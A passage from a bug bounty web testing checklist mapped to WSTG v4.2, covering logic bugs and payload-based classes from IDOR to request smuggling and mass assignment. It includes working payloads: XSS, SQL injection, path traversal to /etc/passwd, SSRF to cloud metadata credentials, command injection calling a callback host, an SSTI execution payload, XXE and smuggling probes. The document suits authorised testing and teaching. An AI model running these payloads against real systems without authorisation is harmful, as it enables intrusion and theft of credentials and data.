- [ ] Features listed: what creates, shows, shares, exports, pays
- [ ] Role model understood
- [ ] Tenancy model understood: orgs, workspaces, teams
- [ ] Inventory sheet filled with the top ten assets and priorities
- [ ] Interesting hosts shortlisted, ten or fewer

## Logic Bugs

The classes where the app does what you told it and the rules are wrong. No payload, no scanner, and the highest payers on most programs.

### 1. Information Disclosure

**WSTG v4.2:** WSTG-INFO-05 (Review Webpage Content for Information Leakage) and WSTG-ERRH-02 (Testing for Stack Traces).

Data or files the app hands out that it should not. Cheap to test, and the most common reason a report comes back Informative, so be strict about what counts.

- [ ] Fuzzing directories
- [ ] GitHub dorking
- [ ] Google dorking
- [ ] Source code
- [ ] Searching in JS files
- [ ] Technology analysis
- [ ] Fetch the usual disclosure suspects: `/actuator/env`, `/.git/config`, `/.env`, `/phpinfo.php`, `/server-status`, `/debug/vars`, `/v2/api-docs`
- [ ] Trigger errors with a bad type, a huge number, a malformed JSON body, then read the stack trace
- [ ] Look for `.map` files and a `.git` directory you can rebuild
- [ ] Check leaked keys and tokens: classify first, then test with one read

**Where to look**

1. **Directory fuzzing** finds backups, `.env`, `.git`, logs, old folders. One hit is worth a week of clicking.
2. **Dorking** finds what they published: `site:example.com ext:env OR ext:sql OR ext:log OR ext:bak`, `intitle:"index of"`, and the GitHub side `org:example-org filename:.env`. Details in [0.5](#05-google-and-github-dorking).
3. **Source code** means a `.git` you can rebuild, a `.zip` in the webroot, a source map, or a repo they forgot was public. Read it, do not dump it.
4. **JS files** carry internal hostnames, endpoints, feature flags and sometimes keys. Grep for `api`, `internal`, `admin`, `token`, `key`.
5. **Technology analysis** is version and stack: a version number alone is nothing, a database password is critical.
6. **Errors** are the cheapest leak. Send a string where an integer goes, a huge number, broken JSON, an array where an object goes. Read the response body, not just the status.

**Leaked keys and tokens**

1. **Classify before testing.** Stripe `pk_` against `sk_`, Firebase web config against a service account, Maps browser key against a server key. Most "leaked keys" are publishable.
2. **Test with one read:** `GET /me`, one list item, a `whoami`. Never a write.
3. **Check the scope.** One public dataset is nothing; the user table is critical.
4. **Test key confusion:** a JWT signed with a found key, a public key accepted as an HMAC secret, an API key accepted as a session token.
5. **Check cloud key restrictions.** A Maps key with no referrer restriction can be billed by anyone: frame it as cost.
6. **Check Firebase:** `https://<project>.firebaseio.com/.json` returning data is a leak.
7. **Check CI:** tokens in Actions logs, `env` from a failed job, a registry token in a public image.

**Hit looks like** `.git` exposure is high: whole source and history. A debug endpoint with secrets is high. A public bucket listing or a live key with real read access is high. A version header, a verbose error with nothing sensitive, or exposed API docs are low or not a bug.

**Proof to save** The URL and the response with values redacted, plus one line on what the data is. For a key: where you found it, the one request, the response, the scope, and only the last four characters of the key.

**Severity** Critical for `.git` or `.env` with live credentials, high for debug endpoints with secrets or a live admin-scope key, medium for a sensitive file read, low for a banner.

### 2. IDORs

**WSTG v4.2:** WSTG-ATHZ-04 (Testing for Insecure Direct Object References).

Reaching data or actions that belong to someone else. The highest paying class on most programs, and the least clever payload. This is where your two-account method does the work.

- [ ] 1 - Reach any user ID (numeric, UUID, slug, base64 of an integer)
- [ ] 2 - Create on their account
- [ ] 3 - Edit their object
- [ ] 4 - Read their object
- [ ] 5 - Delete their object
- [ ] 6 - Add to their object (member, invite, attachment)
- [ ] 7 - Call any function as them (could be IDOR)
- [ ] Replay every request from account A with account B's ids
- [ ] Change one id at a time: path id, body id, header id
- [ ] Try the nested path `/org/1/user/2` and the batch `?ids=1,2,3`
- [ ] Try the write methods: `PUT`, `PATCH`, `DELETE` on the other account's object
- [ ] Find admin endpoints in JS or by guessing `/api/admin/`, `/api/internal/`, `/api/staff/` (the globs `/api/admin/*` and `/internal/*` are the usual shapes), then call them as a normal user
- [ ] Try `X-Original-URL` / `X-Rewrite-URL` on a 403

**The method**

1. **Two accounts, A and B**, in different orgs if the app has orgs.
2. **Collect ids as B** from B's own requests: integers, UUIDv1, short hashes, slugs, base64 of an integer, ids leaked in member lists and exports.
3. **Replay as A**, one change per request. Path id, then body id, then header id. If you change two things you will not know which one worked.
4. **Create as B, request as A.** Then edit, delete and add: items 2 to 6 above are that same object touched five ways.
5. **Try every position:** `/api/orders/{id}`, `/api/orders?order_id={id}`, `{"order_id": id}`, `/api/users/{id}/orders`.
6. **Try the nested form:** `/api/orgs/{myOrg}/users/{theirUser}`. The check may only cover the first id.
7. **Try the batch form:** `?ids=1,2,3` or a JSON array. Filters often miss both nested and batch.
8. **Escalate:** admin paths from JS, `PUT`/`PATCH`/`DELETE` on someone else's object, and `role`, `is_admin`, `org_id` in profile and invite requests. Item 7 above is function-level: the endpoint exists, your role should not reach it.
9. **Test role downgrade:** demote your own admin, replay the old token.

**Hit looks like** A 200 with someone else's data, not a status code. One record, then stop. Invoices, files or an admin action are high; a name and email is low. BFLA on a read is high, on a write is critical.

**Proof to save** A's request with B's id, the response with B's data, one blurred screenshot, a sentence on scale. Both accounts, both created by you.

**Severity** Critical for another tenant's data or an admin action, high for another user's PII.

### 3. Business Logic

**WSTG v4.2:** WSTG-BUSL-01 to WSTG-BUSL-09, the guide's business logic tests.

Making the app do what it never meant to, with valid requests only. The checklist is the shape of it: price, amount, method, integer limits, reset, decimals, removed parameters.

- [ ] Change price to 1$
- [ ] Change amount to -1
- [ ] Change method and play
- [ ] 2,147,483,678
- [ ] Try reset password
- [ ] Try integer and decimal
- [ ] Try to delete parameters
- [ ] Write the flow down, then skip a step: call the final endpoint directly, call step 3 before step 2, send "confirm payment" without paying
- [ ] Abuse trials, credits, invites: trial, cancel, trial again; transfer credits; spend one from two tabs; accept an invite into another org; keep access after removal
- [ ] Beat client-side limits and attack the accounting: UI caps at 5 means send 500; two refunds on one order; a refund bigger than the payment

**What each line above is really testing**

1. **Price to 1$** and **amount to -1**: the server trusts the price and the quantity it is given. Try `-1`, `0`, `0.01`, `1e10`, extra decimals, currency swap, plan id swap.
2. **Change method and play**: swap the payment method, the shipping method, the plan id, the coupon type, and see which check was client-side only.
3. **2,147,483,678**: integer overflow and boundary values. Try the max, max plus one, a negative, and a number bigger than a 32-bit int.
4. **Try reset password**: the reset flow as a logic bug, not a token bug. Reset someone else's password without the token, reuse a token, reset to an email you control.
5. **Integer or decimal**: `1` against `1.5` against `1.0`, and `0.1 + 0.2` style rounding in credits and money.
6. **Delete parameters**: remove the field the check depends on (`price`, `role`, `org_id`, `verified`) and see whether the server defaults to something generous.

**Hit looks like** Financial impact is the report: "unlimited credits at $10 each, in a loop" pays; "I got 100 free credits" is a story. This class gets closed as "by design", so have the sentence that shows what it costs them.

**Proof to save** The requests in order with the account state at each step, a short video, the impact with numbers.

**Severity** Critical for unlimited money or credits, high for a one-off discount or workflow bypass.

## Technical Bugs

The classes with a payload. Work them in the order above on each endpoint you care about, roughly cheapest first.

### 4. Open Redirect

**WSTG v4.2:** WSTG-CLNT-04 (Testing for Client-side URL Redirect).

A link on their domain that sends the user somewhere else. Low alone, and a chain piece in auth flows.

- [ ] Use a bug bounty helper (the "open redirect" payload list) rather than inventing payloads
- [ ] Collect parameters by tool: `gf redirect`, `waybackurls`, `gau`, then grep for `url=`, `next=`, `redirect=`, `return=`, `continue=`, `dest=`
- [ ] Try Base 64
- [ ] `%E3%80%82`
- [ ] Try HTML encode
- [ ] Try `{ http:evil.com }` without `//`
- [ ] Try `%23` or `\`
- [ ] Try `?` after `/`, and try a long URL like `//hackerone.com/assets`
- [ ] Registration, sign out, sign in, add phone
- [ ] Send an absolute URL in `?next=`, `?redirect=`, `?return=`, `?url=`, `?continue=`, logout links, SSO callbacks
- [ ] Test the DOM redirect: `location.href = params.get('next')`

**The filter breaks worth trying**

```
//evil.com
https://target.com@evil.com
https://evil.com#target.com
https://target.com.evil.com
\/\/evil.com
%2f%2fevil.com
/redirect?url=//evil.com
?next=/redirect?url=//evil.com
```

`%E3%80%82` is the ideographic full stop, and some parsers treat it as a dot. `%23` is `#`, which cuts what the filter sees. `\` and `//` are the same thing to a browser but not to every regex. Base64 and HTML encoding are for the parameters that decode before they redirect.

**Hit looks like** Open redirect alone is low or out of scope; in an auth flow it is a chain. A reset link that lands on your host is takeover material. Registration, sign in, sign out and add phone are the flows where the redirect parameter is trusted and forgotten.

**Proof to save** The request, the `Location` header and the landing URL, plus a browser screenshot of the off-site page.

**Severity** Low alone, high when it carries a token or a session.

### 5. HTML Injection

**WSTG v4.2:** WSTG-CLNT-03 (Testing for HTML Injection).

Your HTML in their page, without script execution. Small on its own, and the fastest way to prove a page reflects input before you spend an hour on XSS.

- [ ] Invite
- [ ] Feedback
- [ ] Comment
- [ ] Username
- [ ] Contact us
- [ ] Send `<b>test</b>` and `<h1>test</h1>` first, then look for a rendered tag rather than escaped text
- [ ] Then a form, a link and an image: `<a href=https://example.org>click</a>`, `<form action=...>`, `<img src=x>`

**Hit looks like** Rendered HTML with no script is usually low. It becomes real when the page is one staff read (support ticket, admin panel), when it can carry a fake login form on their domain, or when it is the step before stored XSS.

**Proof to save** The request, the response showing the rendered element, a screenshot of the page.

**Severity** Low to medium, medium when it lands in an admin panel or builds a convincing phishing form on their domain.

### 6. CSRF

**WSTG v4.2:** WSTG-SESS-05 (Testing for Cross Site Request Forgery).

Making the victim's browser do something they did not intend.

- [ ] Update email
- [ ] Change password
- [ ] Add phone
- [ ] Two factor auth
- [ ] Delete account
- [ ] Any function with impact
- [ ] Check the token: exists, tied to the session, actually verified. Remove it, then send a wrong one
- [ ] Check `SameSite`. `Lax` blocks most cross-site POSTs. `None` is the opening, and browsers only accept it with `Secure`. An absent attribute is treated as `Lax` by Chrome, Edge and Firefox, so test it instead of assuming it
- [ ] Change the method: `GET`, `PUT`, or `POST` with `Content-Type: text/plain` (no preflight). If it accepts form encoding, a plain HTML form works

**Hit looks like** CSRF on a state change is real; CSRF on logout is not. The actions on the list above are the ones that pay, because each one ends in takeover or loss of access. Email change plus password reset is the classic chain.

**Proof to save** The PoC HTML file, a video of the action on the victim account, and the request showing the missing protection.

**Severity** Medium for a sensitive action, high if it leads to takeover.

### 7. Clickjacking

**WSTG v4.2:** WSTG-CLNT-09 (Testing for Clickjacking).

Framing their page and getting a click. Only a finding when the click does something worth money or access.

- [ ] Search for `X-Frame-Options` and CSP `frame-ancestors` first
- [ ] Update email
- [ ] Change password
- [ ] Delete account
- [ ] Steal a like, if there are posts
- [ ] Try any sensitive action
- [ ] Frame the page and check a click actually lands on their control

```html
<iframe src="https://target.example/account/email" style="opacity:0.0001;position:absolute;top:0;left:0;width:1000px;height:1000px"></iframe>
<button style="position:absolute;top:300px;left:300px">Win a prize</button>
```

**Hit looks like** Missing headers alone are not a bug. The finding is a framed page where a click changes the email, disables 2FA, approves a payment or grants an OAuth scope. OAuth consent framing is the highest-value version.

**Proof to save** The PoC HTML, a video of the click doing the action, and the response headers showing no protection.

**Severity** Low with nothing sensitive to click, medium to high for a sensitive action.

### 8. File Upload

**WSTG v4.2:** WSTG-BUSL-08 (Test Upload of Unexpected File Types) and WSTG-BUSL-09 (Test Upload of Malicious Files).

A file you control on their server where it executes, or a file they serve back to someone else.

- [ ] Try `.SVG`
- [ ] Try `.PDF`
- [ ] Try null byte
- [ ] Key sensitivity
- [ ] Try path traversal
- [ ] Other extension
- [ ] Upload a `.txt` and a real `.png` first, and note the stored URL and where it is served from
- [ ] Break the content type and magic bytes: `Content-Type: image/png` with code inside, `GIF89a` followed by code, polyglots
- [ ] Check the resize pipeline. Re-encoding may kill the payload; if it does not re-encode, the original sits on disk

**What each line above is really testing**

1. **`.SVG`** is XML, so it carries script. A served SVG is stored XSS on their domain.
2. **`.PDF`** with JavaScript, or a PDF that is really a redirect. Also a way past extension filters.
3. **Null byte**: `shell.php%00.jpg`, `shell.asp\x00.png`. Old parsers stop at the null.
4. **Key sensitive**: does the upload key, the storage path or the filename control where the file lands and who can read it.
5. **Path traversal** in the filename: `../../../../var/www/html/x.php`.
6. **Other extension**: `.php`, `.php5`, `.phtml`, `.jsp`, `.aspx`, `.html`, `.svg`, then `shell.php.jpg`, `shell.jpg.php`, `shell.PHP`.

**Hit looks like** A stored file that executes is RCE; one that renders is stored XSS. A separate user-content domain is safe; their own origin is not.

**Proof to save** The upload request, the stored URL, the output of the executed file, and the request that read a local file.

**Severity** Critical for code execution, high for reading config or secrets, medium for HTML or SVG XSS.

### 9. XSS

**WSTG v4.2:** WSTG-INPV-01 (Testing for Reflected Cross Site Scripting), WSTG-INPV-02 (Testing for Stored Cross Site Scripting) and WSTG-CLNT-01 (Testing for DOM-based Cross Site Scripting).

Your JavaScript running in someone else's browser where it matters. Prove the session, not `alert(1)`.

- [ ] Try `'"><` and search where it reflects
- [ ] Try Unicode
- [ ] Try hex
- [ ] Try double URL encoded
- [ ] `alert`, `confirm`, `print`, `write`, `prompt`
- [ ] Look up the framework version (Angular, jQuery, old libraries) for a known XSS gadget
- [ ] Do not give up
- [ ] Send a unique marker and find where it lands: body, attribute, script, JSON, header
- [ ] Go blind where staff read data: tickets, feedback, user agent, referer, file names. The payload calls back with the DOM and cookies
- [ ] Push past the WAF: case, entities, `onpointerover`, `<details open ontoggle=`
- [ ] Trace DOM XSS from `innerHTML`, `eval`, `document.write` back to `location`, `postMessage`, `localStorage`
- [ ] Prove impact past `alert(1)`: read the session, read the CSRF token, act as the victim

**Payload by context**

```
HTML body        <img src=x onerror=alert(1)>
HTML body        <svg onload=alert(1)>
attribute        " onmouseover="alert(1)
attribute        '><script>alert(1)</script>
inside script    </script><script>alert(1)</script>
inside script    '-alert(1)-'
href/src         javascript:alert(1)
no parens        <img src=x onerror=alert`1`>
blind            <script src=//my.collab/x.js></script>
```

The encoding lines above are for the filters that only block the plain shape: Unicode escapes, hex entities, double URL encoding. If `<` is encoded everywhere, find another sink instead of another payload. The version line is for known framework gadgets (AngularJS sandbox escapes, old jQuery `html()`).

**Hit looks like** Stored XSS in an admin panel is the best kind: it runs with admin rights. Self-XSS pays nothing. XSS behind auth that only the victim reaches still counts.

**Proof to save** The request, the response with the payload in context, a screenshot of the script running, what an attacker gains.

**Severity** Low for reflected with no session access, medium for stored on a normal page, high for admin context or token theft.

### 10. SQL Injection

**WSTG v4.2:** WSTG-INPV-05 (Testing for SQL Injection).

Getting the database to answer questions it should not.

- [ ] Search in any parameter (id, or check stock)
- [ ] Try to make an error (`'`, `"`, `OR 1 = 1`)
- [ ] `UNION SELECT NULL,NULL`
- [ ] `ORDER BY 1` and count up, to find the number of columns
- [ ] Try `sleep` and payload lists for the rest
- [ ] Tool: sqlmap
- [ ] Quote, then a boolean pair: `'` then `' AND 1=1-- -` against `' AND 1=2-- -`
- [ ] Then time: `'||pg_sleep(5)-- -` or `';WAITFOR DELAY '0:0:5'-- -`. Three clean requests first, a one-off delay is not proof
- [ ] Fingerprint the database from errors or behaviour: MySQL, Postgres, MSSQL, Oracle, SQLite
- [ ] Prove with a read, not a dump: `UNION SELECT` a constant, then `version()`, then one named column. Stop there
- [ ] Second order: store the payload in a profile field, then trigger the admin report that uses it

**sqlmap, correctly**

```bash
sqlmap -u "https://target.example/item?id=1" --level 2 --risk 1 --technique=BEUST --delay 2 --batch
```

Confirm only. Never `--dump`, never `--os-shell` on a live target.

**Hit looks like** A boolean difference is enough to report. An error leaking the query is disclosure on its own. ORM apps still fall through raw queries, order-by params and search.

**Proof to save** The request, the true/false pair or the delay timings, the fingerprint, one row if you did a union read.

**Severity** Critical for confirmed injection with data access, high for blind with control, medium for a query leak.

### 11. Local File Include

**WSTG v4.2:** WSTG-ATHZ-01 (Testing Directory Traversal File Include), and the file-inclusion sub-test WSTG-INPV-11.1 (Testing for Local File Inclusion).

A parameter that takes a filename, used to read a file or include one.

- [ ] Search any user input that takes a file name
- [ ] Simple case `../`
- [ ] Absolute path `/etc/passwd`
- [ ] Stripped `....//....//`
- [ ] Double URL encode
- [ ] Try full path
- [ ] Try null byte
- [ ] Then read for value, not for proof: `.env`, `config.php`, `/proc/self/environ`, SSH keys, cloud metadata
- [ ] Check whether the include executes: an LFI that loads PHP is RCE territory

**The shapes**

```
../../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
....//....//....//etc/passwd
..%252f..%252f..%252fetc%252fpasswd
/etc/passwd
C:\Windows\win.ini
..\..\..\..\Windows\win.ini
```

The stripped line is for the filter that removes `../` once, which leaves a valid `../` behind. Double encoding is for the filter that decodes once.

**Hit looks like** `/etc/passwd` is proof, not the goal: the goal is config with credentials. An include that loads a file you can influence is RCE.

**Proof to save** The request and the response with the file content, redacted where it holds secrets.

**Severity** High for reading config or secrets, critical when the include executes.

### 12. CORS

**WSTG v4.2:** WSTG-CLNT-07 (Testing Cross Origin Resource Sharing).

Reading data across origins. Only a bug when credentials come with it.

- [ ] Search any response with data
- [ ] Use `Origin:`
- [ ] Try a subdomain
- [ ] Try `null`
- [ ] Look for the bad patterns: reflected origin with `Allow-Credentials: true` is full read; `null` accepted is a bug; a regex trusting any subdomain means any takeover becomes a full read
- [ ] Confirm in a browser: a page that fetches with `credentials: 'include'` and prints the response. Check the preflight too
- [ ] Grep `addEventListener('message'` and read what it does with `event.data`, and whether it checks `event.origin`
- [ ] Post a message from another origin via an iframe. A payload reaching `eval`, `innerHTML` or a redirect is the bug. Also check `targetOrigin: '*'` with a token

```bash
curl -s -I https://api.example.com/me -H 'Origin: https://evil.com'
```

**Hit looks like** CORS without credentials is not a bug. The finding is credentials plus a reflected or wildcard origin, and the impact sentence is what pays. For postMessage, the listener at the sink is the finding.

**Proof to save** The headers, a working HTML PoC, a screenshot of the stolen data. For postMessage, the listener code and the message at the sink.

**Severity** High for credentialed reads of sensitive data or postMessage to XSS, medium for low-sensitivity data.

### 13. Host Header Attacks

**WSTG v4.2:** WSTG-INPV-17 (Testing for Host Header Injection).

The app trusting a host you control. Ends in password reset takeover, cache poisoning, or a redirect you own.

- [ ] Access local resources
- [ ] `localhost` or `127.0.0.1` in the host
- [ ] `X-Forwarded-Host:`
- [ ] Reset password (`evil.com`)
- [ ] XSS
- [ ] Change the host and watch: `Host: evil.com`, then `X-Forwarded-Host`, `X-Forwarded-For`, `X-Host`, `X-Original-URL`, `Forwarded`
- [ ] Look for reflection. `evil.com` in a reset link is takeover; an absolute redirect to it is an open redirect
- [ ] Confirm the cache with two identical requests, comparing `Age`, `X-Cache`, `CF-Cache-Status`
- [ ] Find an unkeyed input, poison with a marker (`test123`), then request without the header. Marker back means poisoned
- [ ] Escalate to a script or another user's content. Cache deception is the other direction: get `/account` cached by requesting `/account.css`

**Hit looks like** A reflected host with no cache is still a finding if it lands in a reset link. Poisoning your own response is not poisoning everyone: show a fresh session getting it. `localhost` and `127.0.0.1` in a host header reach internal panels and admin-only routes.

**Proof to save** The request with the unkeyed header, the cached response with the marker, a clean session getting it, and for reset: the email with your host in the link.

**Severity** High for poisoning all users or host header takeover, medium for deception of your own page.

### 14. SSRF

**WSTG v4.2:** WSTG-INPV-19 (Testing for Server-Side Request Forgery).

Making the server send a request you control. Access to internal resources is the point.

- [ ] Test anything that has a URL or a link
- [ ] `http:/localhost/`
- [ ] `127.0.0.1` or `192.168.0.1` (real life)
- [ ] For bypass, use the payloads from payloadsallthethings
- [ ] Point it at your listener first. A Collaborator hostname in the URL field proves the fetch
- [ ] Point it inward: `http://[::1]/`, `http://169.254.169.254/latest/meta-data/`, `http://metadata.google.internal/computeMetadata/v1/` (+ `Metadata-Flavor: Google`), Azure `169.254.169.254/metadata/instance?api-version=2021-02-01` (+ `Metadata: true`), then internal ranges on 6379, 9200, 8500, 2375, 8080
- [ ] Use a redirect: a URL on your server that 302s to `169.254.169.254` beats first-hop-only filters. Or DNS rebinding (`rebind.network`)
- [ ] Read the metadata path `iam/security-credentials/` and stop there

**The filter breaks**

```
http://127.1/
http://0.0.0.0/
http://2130706433/
http://017700000001/
http://127.0.0.1.nip.io/
http://[::ffff:127.0.0.1]/
http://127.0.0.1:80@evil.com
http://evil.com#@127.0.0.1
```

**Hit looks like** A callback alone is medium. Metadata credentials are the top of the ladder: with keys you stop and report. A Redis error or Elasticsearch banner is proof of internal access.

**Proof to save** The request, the callback log with timestamps and source IP, the internal response (redacted).

**Severity** Critical for metadata or full-read internal services, high for admin interfaces, medium for blind with a callback.

### 15. Race Conditions

**WSTG v4.2:** no matching test. The guide has no concurrency test; WSTG-BUSL-04 (Test for Process Timing) is about timing, not races.

The same request many times at the same instant, for an effect intended once. The "limit race": the limit exists but the window does not.

- [ ] Create accounts
- [ ] Forget password
- [ ] And so on: coupon, gift card, referral, one-time code, withdrawal, vote, invite acceptance, one free trial, OTP verify
- [ ] Find a check-then-act rule, then send a parallel burst. Burp's "send group in parallel" (single-packet attack) on HTTP/2; otherwise Turbo Intruder or 20 to 50 threads
- [ ] Count the effect, not the responses. Twenty 200s mean nothing; twenty credits is the finding
- [ ] Do the two-request version: two accounts, one coupon, one code, sent together
- [ ] Test the limit overrun: "max 3 per user" with 20 parallel requests that all pass

**Rate limits**

1. **Count the limit.** 20 requests, then 100. Watch for 429s, captchas, lockouts, or nothing.
2. **Test the bypass routes:** `X-Forwarded-For` rotation, a new session, the mobile API, param casing, HTTP/2 batching.
3. **Read the response difference.** "Invalid" against "expired" plus no limit is a full bypass.
4. **Test the enumeration endpoints.** Username and email checks are usually unlimited by design.
5. **Remember the rule:** rate limiting alone is informational; what the missing limit lets you do is the finding.

**Hit looks like** The bug is the double effect: check the balance, count or list afterwards. HTTP/2 single-packet is what lands on modern stacks. Creating accounts in parallel breaks the "one per person" rule. Reset in parallel gives multiple valid tokens.

**Proof to save** The requests with timestamps, the before and after state, the endpoint. A short recording of the burst.

**Severity** High for money or credits, medium for business limits. Never race shared data you do not own.

### 16. 2FA

**WSTG v4.2:** no matching test. The guide has no second-factor test; WSTG-ATHN-04 (Testing for Bypassing Authentication Schema) is the nearest and does not cover 2FA.

The second factor, bypassed. Each line below is a different bypass, and the first four are the classic ones.

- [ ] Try brute force
- [ ] Drop page of OTP
- [ ] Code back in response
- [ ] Use another user's code
- [ ] Check the code is missing on one endpoint: the API path, the "disable 2FA" action, the password change
- [ ] Check reuse: same code twice, same code on another account, code still valid after ten wrong tries
- [ ] Check the session is not issued before verification: grab the cookie at the OTP step, then use it
- [ ] Check resend for sequential codes

**What each line above is really testing**

1. **Brute force**: no limit on the OTP endpoint. 100 requests prove it, do not run the million.
2. **Drop page of OTP**: skip the OTP step by calling the next endpoint directly, or by going back and re-posting the login.
3. **Code back in response**: the OTP is in the JSON, a header, or a log the app returns.
4. **Use another user's code**: the code is not tied to the account, so your code unlocks someone else's login.

**Hit looks like** A code not tied to the user is takeover. Missing 2FA on one endpoint is a bypass, medium on its own. Enumeration plus no limit plus a weak policy is one chain, not three findings.

**Proof to save** Both accounts, the bypass request, a numbered reproduction or a video with timestamps.

**Severity** High to critical for takeover, medium for a single-endpoint bypass.

### 17. JWT

**WSTG v4.2:** no matching test. v4.2 tests the session, not the token: nothing there covers the JWT header, the signature or `alg: none`.

The token the server trusts too much. The first six lines below are the six attacks.

- [ ] Basic attack: decode it, read every claim, and see which one the server acts on
- [ ] Try sign none
- [ ] Brute force
- [ ] Attack `jku`
- [ ] Attack `jwk`
- [ ] `kid` traversal and injection
- [ ] Claim tampering: `role`, `tenant`, `scope`, `exp`, `sub`

```bash
# decode the payload
cut -d. -f2 token | tr '_-' '/+' | base64 -d 2>/dev/null
```

**What each line above is really testing**

1. **Basic attack**: what does the server trust unchecked. If `role` or `tenant` is in the token and the app never re-checks it, you have escalation.
2. **Sign none**: `alg:none` with the signature removed, accepted by a lazy library.
3. **Brute force**: HS256 with a weak secret, cracked offline with `hashcat -m 16500` or `jwt_tool`. No requests to the target.
4. **`jku`**: point the header at your own JWKS URL, sign with your key, and the server fetches yours.
5. **`jwk`**: embed your public key in the header itself. If the server trusts it, you signed the token.
6. **`kid`**: path traversal to a file you know (`../../dev/null`), or SQL injection in the key id lookup.

**Hit looks like** The finding is what the token lets you do. `role` in a trusted JWT is escalation, so prove it by reaching an admin endpoint. A weak secret alone is only a finding if you can forge a token the app accepts.

**Proof to save** The decoded token, the tampered token, the response that accepted it, the endpoint that shows the privilege.

**Severity** Critical for tampering that reaches admin or other users' data, medium for sessions surviving logout.

### 18. Authentication Flows

**WSTG v4.2:** WSTG-ATHN-01 to WSTG-ATHN-10, the guide's authentication tests.

Register, login, reset, MFA, OAuth. Takeover is the payout.

- [ ] Enumerate: register an existing email, reset one, log in with a wrong password. Compare status, body, timing
- [ ] Attack reset: short or predictable token, token not tied to the user (change the email, keep the token), reusable token, `X-Forwarded-Host` in the link, token leaked via `Referer`
- [ ] Break OAuth: `redirect_uri` manipulation, missing `state`, `response_type=token` in the fragment, weak `scope`, victim's email pre-registered at the provider
- [ ] Replay the cookie after logout, and send 20 wrong passwords on your own account to see what stops you
- [ ] Check the reset token is invalidated after use, after a new request, and after a password change

**Hit looks like** A reset token not tied to the user is takeover, and that is the report. Enumeration alone is low; with no login limit it is a chain.

**Proof to save** Both accounts, the bypass request, a numbered reproduction or video with timestamps.

**Severity** High to critical for takeover, medium for a single-endpoint bypass.

### 19. Sessions and Cookies

**WSTG v4.2:** WSTG-SESS-02 (Testing for Cookies Attributes), WSTG-SESS-03 (Testing for Session Fixation) and WSTG-SESS-06 (Testing for Logout Functionality).

How the app identifies a user, and the gap between identified and authorized.

- [ ] Read the cookie: `HttpOnly`, `Secure`, `SameSite`, scope, expiry
- [ ] Session fixation: grab an id before login, log in, see if it survives
- [ ] Replay the cookie after logout, a password change, account deletion
- [ ] Try a staging token against production, and an old token against the new deploy
- [ ] Check whether the session is tied to the device, IP or user agent, and whether that check can be skipped
- [ ] Check the logout actually invalidates server side, not just in the browser

**Hit looks like** Missing `HttpOnly` with no XSS is not a bug. A session that survives logout, or that keeps working after a password change, is. Session fixation plus an app that never rotates the id is account takeover with one link.

**Proof to save** The cookie before and after, the request that still works, the timestamp.

**Severity** Medium for sessions surviving logout, high when a stolen or fixed session reaches another user.

### 20. Command Injection and SSTI

**WSTG v4.2:** WSTG-INPV-12 (Testing for Command Injection) and WSTG-INPV-18 (Testing for Server-side Template Injection).

Turning an input into code the server runs.

- [ ] Arithmetic first: `; sleep 5`, `| sleep 5`, `&& sleep 5`, `$(sleep 5)`, backticks
- [ ] Then a callback: `; nslookup my.collab.host` or `; curl http://my.collab.host`
- [ ] SSTI tree: `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`, `{7*7}`. A `49` means it evaluated. `{{7*'7'}}` gives `7777777` on Twig, `49` on Jinja2
- [ ] Escalate by reading only: Jinja2 `{{config}}`, `{{self.__init__.__globals__}}`; Freemarker `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`
- [ ] Test every field that reaches a document: invoice notes, PDF headers, labels, email templates. A worker may have more permissions than the web process

**Hit looks like** `id`, `whoami`, `hostname`, `uname -a`. That is the whole list: no writes, no reverse shells. SSTI is missed because people test `{{7*7}}` in HTML when the template is in an email.

**Proof to save** The request, the timing or callback, the command output, the engine name.

**Severity** Critical. Object access through SSTI is critical, arithmetic only is high.

### 21. XXE and Deserialisation

**WSTG v4.2:** WSTG-INPV-07 (Testing for XML Injection) for XXE. v4.2 has no test for deserialisation.

Making the parser do more than parse.

- [ ] Send an external entity at your listener
- [ ] Read a file if it resolves. Blind needs a parameter entity and an out-of-band DTD
- [ ] Try unexpected places: SVG upload, DOCX re-zipped with a DOCTYPE, SAML assertions, JSON endpoints forced to `application/xml`, an entity pointing at `169.254.169.254`
- [ ] Deserialisation formats: `rO0AB` / `aced0005` Java, `O:8:"stdClass"` PHP, pickle, .NET `ViewState`. Look at cookies, hidden fields, base64 blobs
- [ ] Prove with a harmless gadget: a DNS lookup from `ysoserial`, `phpggc` or `ysoserial.net`

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://my.collab.host/x">]>
<foo>&xxe;</foo>
```

**Hit looks like** A file read is high unless the file has credentials. Blind XXE with out-of-band exfiltration is a full finding. Deserialisation on a public endpoint is critical but breaks things, so prove with a callback.

**Proof to save** The XML payload, the response with the file content or the out-of-band log, the blob and gadget.

**Severity** Critical for RCE through deserialisation, high for a sensitive file read, medium for a blind callback.

### 22. Request Smuggling

**WSTG v4.2:** WSTG-INPV-15 (Testing for HTTP Splitting Smuggling).

Front end and back end disagreeing about where a request ends.

- [ ] Confirm two servers with different parsing: a CDN or load balancer plus a different server behind it
- [ ] Probe CL.TE and TE.CL
- [ ] Use a tool: Burp's HTTP Request Smuggler or `smuggler.py`. Manual timing is noisy
- [ ] Prove it with a detectable effect: smuggle a request to a non-existent path and see a 404 in the next response
- [ ] Try HTTP/2 downgrade variants: header casing, `Transfer-Encoding` through `:path`

```
CL.TE probe:
POST / HTTP/1.1
Host: target
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

```
TE.CL probe:
POST / HTTP/1.1
Host: target
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```

**Hit looks like** The most dangerous class to test on production: a successful smuggle touches other users' requests. One probe, one proof, then stop.

**Proof to save** The raw request pair, the response showing the effect, the timing.

**Severity** Critical when it lands, high if it only causes desync errors.

### 23. Mass Assignment

**WSTG v4.2:** no matching test. WSTG-BUSL-01 (Test Business Logic Data Validation) is the nearest; the guide has nothing on object properties the client should not be able to set.

Sending fields the client never sends and getting them accepted.

- [ ] Get the object shape from `GET /api/users/me` and copy every field
- [ ] Send them all back on `PATCH`, then `GET` again: `{"role":"admin","is_verified":true,"plan":"enterprise","credits":99999}`
- [ ] Add the fields that are not in the response: `is_admin`, `is_staff`, `permissions`, `roles`, `org_id`, `tenant_id`, `account_type`, `email_verified`, `mfa_enabled`, `balance`
- [ ] Change the type: `"role": ["admin"]`, `{"role":{"id":1}}`
